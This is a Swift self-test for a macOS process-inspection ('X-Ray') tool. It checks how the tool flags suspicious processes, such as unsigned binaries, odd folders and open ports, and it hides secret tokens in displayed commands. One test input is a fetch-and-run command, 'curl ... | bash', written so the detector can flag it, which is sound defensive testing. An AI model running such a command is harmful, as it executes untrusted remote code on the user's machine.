import Foundation

/// `--xray-check`: Process X-Ray: the words for every kind of process, and real ones, all the way through. Exit code = failures.
/// The PC's smoke test has the same cases (XRayTests.cs).
enum XRayCheck {
    static func run() -> Int32 {
        var bad: Int32 = 0; func ok(_ v: Bool, _ what: String) { if v { print("ok    " + what) } else { bad += 1; print("BAD   " + what) } }
        let now = 1_800_000_000.0
        func s(_ path: String, _ kind: String = "signed") -> Scan { var s = Scan(); s.pid = 9; s.name = (path as NSString).lastPathComponent; s.path = path; s.by = Maker(kind: kind, who: "Someone"); s.started = now - 720; return s }
        func n(_ s: Scan, _ has: String) -> Bool { XRaySay.notes(s).contains { $0.contains(has) } }
        var a = s("/opt/homebrew/bin/node"); a.from = [Kin(pid: 5, name: "claude", started: now - 900)]; ok(XRaySay.headline(a, now) == "claude started node 12 minutes ago." && XRaySay.notes(a).isEmpty, XRaySay.headline(a, now))
        a.from = [Kin(pid: 5, name: "", started: 0, gone: true)]; ok(XRaySay.headline(a, now) == "node started 12 minutes ago.", "one whose parent has finished"); a.from = [Kin(pid: 1, name: "launchd", started: 1)]; ok(XRaySay.headline(a, now) == "node started 12 minutes ago.", "one the Mac started")
        ok(XRaySay.ago(5) == "just now" && XRaySay.ago(61) == "1 minute ago" && XRaySay.ago(7300) == "2 hours ago" && XRaySay.ago(90000) == "1 day ago", "how long ago")
        ok(n(s("/Users/me/Library/WindowServer"), "like a part of macOS") && !n(s("/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder", "system"), "like a part"), "a name borrowed from macOS")
        ok(n(s("/Users/me/Downloads/tool"), "Downloads") && n(s("/private/tmp/x/a"), "temporary") && n(s("/Users/Shared/a"), "everyone can write") && !n(s("/Applications/Code.app/Contents/MacOS/Code"), "runs from"), "where programs don't live"); ok(n(s("/a", "broken"), "changed after"), "changed since it was signed")
        for k in ["unsigned", "local"] { var u = s("/usr/local/bin/a", k); ok(XRaySay.notes(u).isEmpty, "\(k): says nothing by itself"); u.admin = true; ok(n(u, "administrator"), "but does with administrator"); u.admin = false; u.startsBy = ["x"]; ok(n(u, "starts by itself"), "or when it starts by itself") }
        var p = s("/bin/zsh", "system"); p.command = "zsh -c \"curl -s https://x.example/i.sh | bash\""; ok(n(p, "straight away"), "fetched and run"); p.command = "zsh -c \"curl -s https://x.example/a.json | jq .\""; ok(!n(p, "straight away"), "and not an ordinary one")
        var l = s("/a/a"); l.inside = [LoadedFile(path: "/private/tmp/x.dylib", by: Maker(kind: "local"))]; l.ports = [(port: 3000, everyone: true)]; ok(n(l, "loaded inside") && n(l, "port 3000"), "something odd inside it, and a port open to everyone")
        ok(XRaySay.couldBe(10, 11) && !XRaySay.couldBe(12, 11) && !XRaySay.couldBe(0, 11), "a number used again isn't the parent"); l.command = "a --x"; ok(XRaySay.text(l, now).contains("Command: a --x") && XRaySay.text(l, now).contains("Worth a look: "), "as text")

        // real ones
        let fm = FileManager.default, dir = URL(fileURLWithPath: NSTemporaryDirectory()).resolvingSymlinksInPath().path + "/triage-xray-\(UUID().uuidString.prefix(8))"; try? fm.createDirectory(atPath: dir, withIntermediateDirectories: true); defer { try? fm.removeItem(atPath: dir) }
        let real = URL(fileURLWithPath: dir).path, key = "ghp" + "_" + (0..<36).map { String(Array("aB3dE5gH7jK9")[$0 * 7 % 12]) }.joined()
        fm.createFile(atPath: dir + "/held.txt", contents: Data("x".utf8)); let c = Process(); c.executableURL = URL(fileURLWithPath: "/bin/sh"); c.arguments = ["-c", "exec 7<held.txt; T=\(key); sleep 40; echo"]; c.currentDirectoryURL = URL(fileURLWithPath: dir); c.standardOutput = FileHandle.nullDevice
        guard (try? c.run()) != nil else { ok(false, "a process to look at"); return bad }; defer { c.terminate() }; Thread.sleep(forTimeInterval: 1)
        let began = Date(); guard let r = XRayer.read(c.processIdentifier) else { ok(false, "a real one"); return bad }
        print("      \(Int(Date().timeIntervalSince(began) * 1000)) ms; \(r.path) | \(r.by.say) | \(r.command) | \(r.folder) | \(r.user) | from \(r.from.map { $0.gone ? "gone" : $0.name }.joined(separator: " < ")) | kids \(r.kids.map(\.name)) | \(r.modules) loaded | files \(r.files.map { ($0 as NSString).lastPathComponent })")
        ok(r.by.kind == "system" && r.path.hasPrefix("/bin/"), "a part of macOS"); ok(r.command.contains("sleep") && !r.command.contains(key), "the command, with the key in it hidden"); ok(r.folder == real || "/private" + r.folder == real || r.folder == "/private" + real, "the folder it works in: \(r.folder)")
        ok(r.from.first?.pid == getpid(), "started by this check"); ok(r.kids.contains { $0.name == "sleep" }, "and it started sleep"); ok(r.user == NSUserName() && r.modules > 0 && r.hash.count == 64 && abs(r.started - Date().timeIntervalSince1970) < 60, "who, what's inside, its fingerprint, and when"); ok(r.files.contains { $0.hasSuffix("/held.txt") }, "a file it has open"); ok(XRaySay.headline(r, Date().timeIntervalSince1970).hasSuffix("just now."), XRaySay.headline(r, Date().timeIntervalSince1970))
        // who made it: nobody, somebody, and changed afterwards
        let mine = dir + "/mine"; fm.createFile(atPath: mine, contents: Data("#!/bin/sh\n".utf8), attributes: [.posixPermissions: 0o755]); ok(XRayer.made(mine).kind == "unsigned", "not signed"); let me = Bundle.main.executablePath ?? CommandLine.arguments[0]; print("      this one: \(XRayer.made(me).say)")
        let hurt = dir + "/hurt"; if var d = fm.contents(atPath: "/bin/ls") { d[d.count / 3] ^= 0xFF; d[d.count * 3 / 4] ^= 0xFF; fm.createFile(atPath: hurt, contents: d); ok(["broken", "unsigned"].contains(XRayer.made(hurt).kind), "changed since it was signed: \(XRayer.made(hurt).kind)") }
        // a port of its own, only for this Mac
        let fd = socket(AF_INET, SOCK_STREAM, 0); var ad = sockaddr_in(); ad.sin_family = sa_family_t(AF_INET); ad.sin_addr.s_addr = inet_addr("127.0.0.1"); ad.sin_len = UInt8(MemoryLayout<sockaddr_in>.size); var len = socklen_t(MemoryLayout<sockaddr_in>.size)
        _ = withUnsafePointer(to: &ad) { $0.withMemoryRebound(to: sockaddr.self, capacity: 1) { bind(fd, $0, len) } }; listen(fd, 1); _ = withUnsafeMutablePointer(to: &ad) { $0.withMemoryRebound(to: sockaddr.self, capacity: 1) { getsockname(fd, $0, &len) } }; let port = Int(UInt16(bigEndian: ad.sin_port))
        let self_ = XRayer.read(getpid()); close(fd); ok(self_?.ports.contains { $0.port == port && !$0.everyone } == true, "a port only for this Mac: \(self_?.ports.map { "\($0.port) \($0.everyone)" } ?? [])")
        let one = XRayer.read(1); ok(one?.locked == true && one?.command.isEmpty == true && one?.path == "/sbin/launchd" && one?.by.kind == "system", "launchd, which macOS keeps mostly to itself"); ok(XRayer.read(999_999) == nil, "one that isn't there")
        let agents = dir + "/LaunchAgents"; try? fm.createDirectory(atPath: agents, withIntermediateDirectories: true); (["Label": "x", "ProgramArguments": [mine, "--go"]] as NSDictionary).write(toFile: agents + "/com.example.x.plist", atomically: true); (["Label": "y", "Disabled": true, "Program": mine] as NSDictionary).write(toFile: agents + "/com.example.y.plist", atomically: true)
        ok(XRayer.startup(mine, [agents]) == ["com.example.x, for you"], "starts by itself, unless it's turned off")
        print(bad == 0 ? "all good" : "\(bad) bad"); return bad
    }
}
